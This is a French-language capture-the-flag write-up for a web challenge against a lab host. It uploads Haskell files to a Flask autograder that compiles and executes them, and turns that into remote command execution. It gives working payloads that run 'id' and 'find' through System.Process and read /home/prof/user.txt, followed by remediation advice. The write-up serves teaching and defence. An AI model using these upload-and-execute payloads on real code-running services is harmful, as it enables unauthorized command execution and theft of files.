# Fun With Functional

- **Catégorie :** web / injection
- **Difficulté :** easy (984 pts)
- **Cible :** `10.10.0.42`
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

<!-- Arbre synthétique : chaque étape mène à la suivante. -->

```text
Port 5001 / application Flask
  └─> Upload d'un fichier .hs
        └─> Le serveur compile le code avec GHC
              └─> Le serveur exécute le programme Haskell
                    └─> RCE via System.Process
                          └─> Recherche de user.txt
                                └─> /home/prof/user.txt
                                      └─> Lecture avec readFile
                                            └─> flag 🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Analyse de contenu / OSINT sur les indices du challenge
- Analyse de redirection HTTP
- Énumération du fonctionnement d'un upload
- Injection / exécution de code arbitraire
- Remote Code Execution (RCE)
- Recherche de fichiers sensibles
- Lecture de fichier local

## Outils utilisés

`nmap`, `curl`, `GHC`, `Haskell`

---

## 1. Reconnaissance — scan Nmap

```bash
nmap -sC -sV 10.10.0.42
```

Sortie pertinente :

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-15 11:43 +0200
Nmap scan report for 10.10.0.42
Host is up (0.035s latency).

Not shown: 998 closed tcp ports (reset)

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
5001/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.13.5)

|_http-server-header: Werkzeug/3.1.8 Python 3.13.5
|_http-title: FUN with functionnal !

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Analyse :** le scan révèle seulement deux services accessibles :

- `22/tcp` : SSH
- `5001/tcp` : application web Flask/Werkzeug

Le port `5001` est le point d'entrée intéressant car le titre du serveur correspond directement au nom du challenge.

Le challenge indique également qu'il est possible d'envoyer un fichier Haskell `.hs` à un outil d'autocorrection. Le message :

> "It's secure because it's in Haskell!"

constitue un indice important sur le vecteur d'attaque.

---

## 2. Upload du fichier Haskell

Pour comprendre le fonctionnement de l'application, création d'un fichier Haskell minimal :

```haskell
main = putStrLn "I love Haskell"
```

Le fichier est enregistré sous :

```text
test.hs
```

Puis envoyé au serveur :

```bash
curl -i -F 'file=@test.hs' http://10.10.0.42:5001/homework
```

Réponse :

```text
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.13.5
Date: Tue, 15 Sep 2026 09:55:28 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 219
Location: /uploads/test.hs
Connection: close

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/uploads/test.hs">/uploads/test.hs</a>. If not, click the link.
```

**Analyse :** l'application accepte le fichier et retourne une redirection HTTP `302` vers :

```text
/uploads/test.hs
```

Le header `Location` révèle donc l'emplacement où le résultat peut être récupéré.

**Technique :** analyse de redirection HTTP et énumération du comportement d'un upload.

---

## 3. Découverte de la compilation et de l'exécution

On récupère le résultat de l'upload :

```bash
curl -i http://10.10.0.42:5001/uploads/test.hs
```

Réponse :

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.5
Date: Tue, 15 Sep 2026 09:55:59 GMT
Content-Disposition: inline; filename=test.hs_results.txt
Content-Type: text/plain; charset=utf-8
Content-Length: 159
Last-Modified: Tue, 15 Sep 2026 09:55:59 GMT
Cache-Control: no-cache
ETag: "1789466159.3486187-159-1225134095"
Accept-Ranges: bytes
Connection: close

[1 of 2] Compiling Main             ( /var/www/html/uploads/test.hs, /var/www/html/uploads/test.o )
[2 of 2] Linking /var/www/html/uploads/test
I love Haskell
```

**Analyse :** cette sortie est la découverte déterminante du challenge.

Le serveur :

1. prend le fichier `.hs` fourni par l'utilisateur ;
2. le compile avec GHC ;
3. crée un binaire dans `/var/www/html/uploads/` ;
4. exécute le programme ;
5. retourne sa sortie.

On passe donc de :

```text
Upload de fichier
```

à :

```text
Upload de code source
        ↓
Compilation
        ↓
Exécution
```

Le code Haskell fourni par l'utilisateur est donc exécuté avec les privilèges du compte qui fait tourner l'application Flask.

**Technique :** exécution de code arbitraire / Remote Code Execution (RCE).

La vulnérabilité existe parce que l'application fait confiance au contenu du fichier `.hs` et l'exécute directement au lieu de le traiter dans un environnement isolé.

---

## 4. Exécution de commandes avec Haskell

Le module Haskell `System.Process` permet à un programme de lancer des processus système.

Exemple de payload :

```haskell
import System.Process

main :: IO ()
main = do
    x <- readProcess "id" [] ""
    putStrLn x
```

Le principe est :

```text
Code Haskell contrôlé par l'utilisateur
              ↓
          GHC compile
              ↓
       Programme exécuté
              ↓
       System.Process
              ↓
       Commande système
```

**Explication :** `readProcess` permet de lancer une commande et de récupérer sa sortie standard. Le serveur exécutant directement notre programme Haskell, cette fonctionnalité devient une primitive d'exécution de commandes sur la machine cible.

À ce stade, une RCE est confirmée.

---

## 5. Recherche de `user.txt`

L'objectif du challenge est de trouver le fichier :

```text
user.txt
```

Une première tentative utilise directement `find` :

```haskell
import System.Process

main :: IO ()
main = do
    x <- readProcess "find" ["/", "-name", "user.txt", "-type", "f"] ""
    putStrLn x
```

Après upload et exécution :

```bash
curl -s -F 'file=@finder.hs' http://10.10.0.42:5001/homework
```

Puis :

```bash
curl -s http://10.10.0.42:5001/uploads/finder.hs
```

Le résultat contient plusieurs erreurs de permissions :

```text
find: ‘/run/sudo’: Permission denied
find: ‘/proc/tty/driver’: Permission denied
find: ‘/proc/1/task/1/fd’: Permission denied
find: ‘/proc/1/fd’: Permission denied
find: ‘/root’: Permission denied
find: ‘/etc/ssl/private’: Permission denied
...
```

Puis :

```text
finder: readCreateProcess: find "/" "-name" "user.txt" "-type" "f" (exit 1): failed
```

**Analyse :** la RCE fonctionne toujours, mais `find /` rencontre des répertoires auxquels l'utilisateur de l'application n'a pas accès.

`readProcess` considère ici le code de retour non nul de `find` comme une erreur.

Il est donc préférable de limiter la recherche aux répertoires intéressants et de masquer les erreurs de permissions.

---

## 6. Recherche ciblée de `user.txt`

Payload utilisée :

```haskell
import System.Process

main :: IO ()
main = do
    x <- readProcess "sh"
         ["-c", "find /home /var/www /tmp -name user.txt -type f 2>/dev/null"]
         ""
    putStrLn x
```

Upload :

```bash
curl -s -F 'file=@finder.hs' http://10.10.0.42:5001/homework
```

Puis récupération du résultat :

```bash
curl -s http://10.10.0.42:5001/uploads/finder.hs
```

Résultat :

```text
[1 of 2] Compiling Main             ( /var/www/html/uploads/finder.hs, /var/www/html/uploads/finder.o ) [Source file changed]
[2 of 2] Linking /var/www/html/uploads/finder [Objects changed]
/home/prof/user.txt
```

**Analyse :** le fichier recherché se trouve à :

```text
/home/prof/user.txt
```

La recherche est limitée à `/home`, `/var/www` et `/tmp`, ce qui évite la majorité des erreurs de permissions rencontrées avec `find /`.

La redirection :

```text
2>/dev/null
```

permet également de supprimer les messages d'erreur envoyés sur `stderr`.

---

## 7. Lecture de `user.txt`

Une fois le chemin découvert, il suffit de lire le fichier depuis Haskell avec `readFile`.

Création de `reader.hs` :

```haskell
main :: IO ()
main = do
    content <- readFile "/home/prof/user.txt"
    putStrLn content
```

Upload :

```bash
curl -s -F 'file=@reader.hs' http://10.10.0.42:5001/homework
```

Puis récupération du résultat :

```bash
curl -s http://10.10.0.42:5001/uploads/reader.hs
```

Résultat :

```text
[1 of 2] Compiling Main             ( /var/www/html/uploads/reader.hs, /var/www/html/uploads/reader.o )
[2 of 2] Linking /var/www/html/uploads/reader
EPI{********}
```

**Analyse :** `readFile` permet de lire directement le contenu de `/home/prof/user.txt`.

Le fichier est accessible avec les permissions du compte exécutant le serveur web, ce qui permet de récupérer le flag.

---

## 8. Récupération du flag

Le flag obtenu est :

```text
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Exécution de code utilisateur** : ne jamais compiler et exécuter directement du code fourni par un utilisateur. Si cette fonctionnalité est réellement nécessaire, utiliser un environnement fortement isolé (conteneur dédié, sandbox, seccomp, namespace, limites CPU/mémoire/réseau et utilisateur non privilégié).

- **Upload de fichiers source** : ne pas considérer l'extension `.hs` comme une mesure de sécurité. Vérifier le contenu et empêcher toute exécution directe du fichier uploadé.

- **Isolation des processus** : exécuter les programmes non fiables avec un compte dédié disposant du minimum de privilèges et sans accès aux fichiers des autres utilisateurs.

- **Accès au système de fichiers** : empêcher le processus web d'accéder à des répertoires contenant des données sensibles comme `/home`, `/root` ou des fichiers de configuration.

- **Répertoire d'upload** : utiliser un répertoire dédié non exécutable pour les fichiers utilisateurs et empêcher le serveur web d'exécuter les fichiers qui y sont déposés.

- **Sandboxing du compilateur** : si une compilation automatique est indispensable, lancer GHC dans une sandbox avec des permissions minimales et un système de fichiers isolé.

- **Contrôle des ressources** : appliquer des limites CPU, mémoire, processus, temps d'exécution et espace disque afin d'empêcher les abus ou les dénis de service.

- **Séparation des données sensibles** : le compte du serveur web ne devrait jamais pouvoir lire les fichiers utilisateurs sensibles qui ne sont pas nécessaires au fonctionnement de l'application.
